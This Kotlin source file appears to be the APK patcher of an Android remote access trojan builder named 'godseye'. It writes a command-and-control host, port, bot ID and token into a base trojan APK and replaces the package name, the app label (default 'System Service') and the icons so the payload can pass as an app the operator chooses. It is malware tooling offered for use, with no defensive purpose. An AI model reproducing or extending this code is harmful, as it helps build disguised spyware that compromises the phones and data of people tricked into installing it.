package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    val versionName: String = "1.0",
    val versionCode: Int    = 1
)

object ApkPatcher {

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfg = """{"c2_host":"${spec.c2Host}","c2_port":${spec.c2Port},"bot_id":"${spec.botId}","gen_id":"${spec.genId}","token_hash":"${spec.tokenHash}","scheme":"${spec.scheme}","path":"/ws"}"""
            .toByteArray(Charsets.UTF_8)

        val out = File(workDir, "patched.apk").apply { delete() }

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    // ── Patch config ──────────────────────────────────
                    if (name == "assets/config.json") {
                        data = cfg
                    }

                    // ── Patch strings.xml ─────────────────────────────
                    if (name == "res/values/strings.xml" && spec.appLabel.isNotBlank()) {
                        var s = data.toString(Charsets.UTF_8)
                        s = s.replace(
                            Regex("""(<string name="app_name">)[^<]*(</string>)""")
                        ) { "${it.groupValues[1]}${spec.appLabel}${it.groupValues[2]}" }
                        s = s.replace("System Service", spec.appLabel)
                        s = s.replace("__APP_NAME__", spec.appLabel)
                        data = s.toByteArray(Charsets.UTF_8)
                    }

                    // ── Patch manifest ────────────────────────────────
                    if (name == "AndroidManifest.xml") {
                        data = patchManifest(data, spec)
                    }

                    // ── Replace icons ─────────────────────────────────
                    // IconForge keys: "res/mipmap-mdpi", "res/mipmap-hdpi", etc.
                    // ZIP entries:    "res/mipmap-hdpi-v4/ic_launcher.png"
                    // "res/mipmap-hdpi-v4/..." startsWith "res/mipmap-hdpi" ✓
                    if (name.endsWith(".png") && spec.iconSet.isNotEmpty()) {
                        val bucket = spec.iconSet.keys.firstOrNull { name.startsWith(it) }
                        if (bucket != null) data = spec.iconSet[bucket]!!
                    }

                    // ── Write entry — preserve original method ─────────
                    // For STORED entries we must update CRC+size to match new data
                    // For DEFLATED entries ZipOutputStream handles compression
                    val entry = ZipEntry(name)
                    if (e.method == ZipEntry.STORED) {
                        entry.method = ZipEntry.STORED
                        entry.size            = data.size.toLong()
                        entry.compressedSize  = data.size.toLong()
                        entry.crc             = crc32(data)
                    } else {
                        entry.method = ZipEntry.DEFLATED
                    }

                    zout.putNextEntry(entry)
                    zout.write(data)
                    zout.closeEntry()

                    zin.closeEntry()
                    e = zin.nextEntry
                }
            }
        }

        return out.readBytes()
    }

    private fun patchManifest(data: ByteArray, spec: PatchSpec): ByteArray {
        var p = data
        if (spec.pkgName.isNotBlank())
            p = replaceUtf16(p, "com.godseye.rat", spec.pkgName)
        if (spec.appLabel.isNotBlank()) {
            p = replaceUtf16(p, "System Service", spec.appLabel)
            p = replaceUtf16(p, "__APP_NAME__",   spec.appLabel)
        }
        if (spec.versionName.isNotBlank() && spec.versionName != "1.0")
            p = replaceUtf16(p, "1.0", spec.versionName)
        return p
    }

    private fun replaceUtf16(data: ByteArray, find: String, replace: String): ByteArray {
        val fb  = find.toByteArray(Charsets.UTF_16LE)
        val rb  = replace.toByteArray(Charsets.UTF_16LE)
        val buf = java.io.ByteArrayOutputStream(data.size + 32)
        var i   = 0
        while (i < data.size) {
            if (i + fb.size <= data.size &&
                data.copyOfRange(i, i + fb.size).contentEquals(fb)) {
                val slot = ByteArray(fb.size)
                rb.copyInto(slot, 0, 0, minOf(rb.size, fb.size))
                buf.write(slot)
                i += fb.size
            } else {
                buf.write(data[i].toInt())
                i++
            }
        }
        return buf.toByteArray()
    }

    private fun crc32(b: ByteArray): Long {
        val c = CRC32()
        c.update(b)
        return c.value
    }
}
